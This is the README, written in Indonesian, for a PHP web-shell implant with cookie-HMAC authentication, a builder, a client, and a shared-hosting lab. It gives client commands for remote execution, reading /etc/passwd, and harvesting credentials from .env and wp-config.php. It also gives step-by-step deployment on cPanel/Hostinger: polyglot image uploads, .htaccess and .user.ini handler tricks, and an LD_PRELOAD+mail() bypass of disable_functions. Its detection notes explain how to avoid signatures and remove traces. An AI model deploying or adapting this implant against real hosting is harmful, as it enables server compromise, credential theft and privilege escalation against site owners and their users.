# PHP implant + lab keamanan shared hosting

Implant PHP ber-otentikasi (HMAC cookie), tanpa `eval`, tanpa nama fungsi
berisiko sebagai literal, plus lab yang mereproduksi profil PHP ala shared
hosting (Hostinger/cPanel) untuk menguji apa yang benar-benar tetap bekerja.

Semua uji di sini berjalan di lab lokal. Tidak ada target pihak ketiga.

## Build

```bash
python3 build.py                 # kunci acak baru, tulis semua varian
python3 build.py --key <hex64>    # pakai ulang kunci
```

Output: `decept.php`, varian ekstensi (`.phtml/.php5/.pht/.phar`),
`decept.jpg` (polyglot GIF89a), `decept.key` (0600, jangan di-upload),
`.htaccess`, `.user.ini`.

## Pakai

```bash
python client.py -u https://host/decept.php -k decept.key probe
python client.py -u https://host/decept.php -k decept.key exec "id; uname -a"
python client.py -u https://host/decept.php -k decept.key read /etc/passwd
python client.py -u https://host/decept.php -k decept.key write /tmp/x.php --data x.php
python client.py -u https://host/decept.php -k decept.key ls /var/www
python client.py -u https://host/decept.php -k decept.key find /var/www
python client.py -u https://host/decept.php -k decept.key bypass "id" --data bypass.so
python client.py -u https://host/decept.php -k decept.key --gif probe   # polyglot .jpg
```

## Protokol

```
Cookie: _p=<b64url(json)>; _q=<hex hmac-sha256(payload)[:16]>
json   {"t": unix, "o": op, "c": arg, "d": b64}
mac    kunci 32 byte, ditanam sebagai 4 fragmen hex
window +-300 detik, hash_equals
```

| op | fungsi |
|---|---|
| `p` | probe: uid, php, sapi, disable_functions, open_basedir, vektor exec, dir writable, ekstensi |
| `e` | eksekusi perintah (fallback proc_open → popen → shell_exec → system/passthru/exec) |
| `r` / `w` / `l` | baca, tulis, daftar file |
| `f` | cari `.env`, `wp-config.php`, `config.php`, `.my.cnf`, dsb. dan tarik baris berisi kredensial |
| `b` | bypass LD_PRELOAD + `mail()`: kirim `.so`, jalankan perintah di proses sendmail |

Respons tanpa cookie valid = 404 biasa, bukan error yang menandai shell.

## Hasil lab (`lab/run_lab.sh`)

Profil `lab/hostinger.ini`: `disable_functions=exec,passthru,shell_exec,system,
proc_open,popen,pcntl_exec,...` + `open_basedir`.

```text
upload tier1 (ekstensi + content-type)  polyglot .jpg lolos, .php ditolak
upload tier2 (finfo + getimagesize)      polyglot lolos (1x1 gif valid)
upload tier3 (re-encode / strip php)     GAGAL: payload dihancurkan
eksekusi polyglot via handler .jpg       jalan
probe                                   semua vektor exec false, mail+putenv true
exec "id"                               [no-exec] (diblokir)
read/write/ls/find                      jalan penuh
bypass LD_PRELOAD+mail                  "id" dieksekusi -> uid=0(root)
profil paranoid (mail/putenv mati)       [no-bypass], tidak crash
```

Catatan: lab ini memakai `php -S` + router yang meniru `AddHandler`, bukan
Apache/LiteSpeed asli. Eksekusi `.jpg` sebagai PHP di shared hosting tergantung
`AllowOverride` dan handler yang diizinkan.

## Deployment di cPanel/Hostinger

1. Cari titik upload yang bisa menulis ke direktori yang dieksekusi
   (`public_html`, `wp-content/uploads` bila ada handler, subdomain docroot,
   direktori dengan `.htaccess` yang diizinkan).
2. Urutan percobaan ekstensi: `.php` → `.phtml` → `.php5` → `.pht` → `.phar`
   → `.jpg` + `.htaccess`. Banyak host hanya mengizinkan `.php`.
3. Kalau upload memeriksa isi: pakai `decept.jpg` (polyglot), lalu upload
   `.htaccess` (kalau dotfile diizinkan) yang menambahkan handler PHP untuk
   ekstensi gambar.
4. Kalau `.htaccess` dilarang: `.user.ini` dengan `auto_prepend_file` dibaca
   PHP-FPM tiap 5 menit (butuh file yang bisa ditunjuk di direktori itu).
5. Kalau eksekusi PHP sama sekali tidak mungkin (direktori non-executable),
   cari path lain: file manager cPanel, cron, atau endpoint aplikasi yang
   menulis ke docroot.
6. Hapus `decept.key` dari server. Simpan lokal saja.

## disable_functions: apa yang tersisa

| Vektor | Syarat | Catatan |
|---|---|---|
| `proc_open`/`popen`/`shell_exec`/`system`/`passthru`/`exec` | salah satu tidak didaftar | probe melaporkan mana yang hidup |
| LD_PRELOAD + `mail()` | `mail`, `putenv` hidup, ada binary sendmail, arsitektur `.so` cocok | terbukti di lab; di host nyata sangat sering berhasil |
| `imap_open()` | ekstensi imap ada dan tidak didaftar | biasanya dimatikan |
| FFI | `ffi.enable=true` (jarang di shared) | cek `ffi` di probe |
| ImageMagick delegate | `imagick` ada + policy longgar | bisa eksekusi via delegate |
| PHP-FPM socket | akses ke unix socket + FastCGI | butuh path socket dari probe/`ls` |
| Cron / file manager panel | kredensial panel | di luar implant |

Kalau `mail`/`putenv` juga dimatikan (profil paranoid), implant tetap bekerja
untuk baca/tulis/cari kredensial, dan itu biasanya sudah cukup untuk naik ke
langkah berikutnya (kredensial DB, token panel, SSH key).

## Detection notes

- Tidak ada `eval`, `assert`, `base64_decode+eval`, atau literal `system($_GET)`:
  signature web shell klasik tidak cocok.
- Yang bisa menangkap: AV/EDR dengan perilaku dinamis (proses PHP memanggil
  `mail` lalu anaknya memuat `.so` aneh), Imunify360/WAF yang melihat pola
  `putenv`+`LD_PRELOAD`, dan deteksi koneksi keluar.
- Pengurangan jejak: nama file acak, tanpa komentar, hapus setelah dipakai,
  jangan simpan `decept.key` di server, pakai HTTPS biasa.
- `find` membaca file sampai 64 KB per file; jangan dijalankan di `/` pada host
  produksi.

## Struktur

```
decept.php.tpl      template (kunci diganti build.py)
build.py            generator + varian + polyglot
client.py           klien penanda tangan
bypass/ld.c         .so LD_PRELOAD (lepas LD_PRELOAD sebelum system -> bukan fork bomb)
lab/hostinger.ini   profil shared hosting
lab/paranoid.ini    profil paling ketat
lab/upload.php      upload 3 tingkat
lab/router.php      meniru AddHandler PHP untuk .jpg
lab/run_lab.sh      orkestrasi uji PASS/FAIL
```
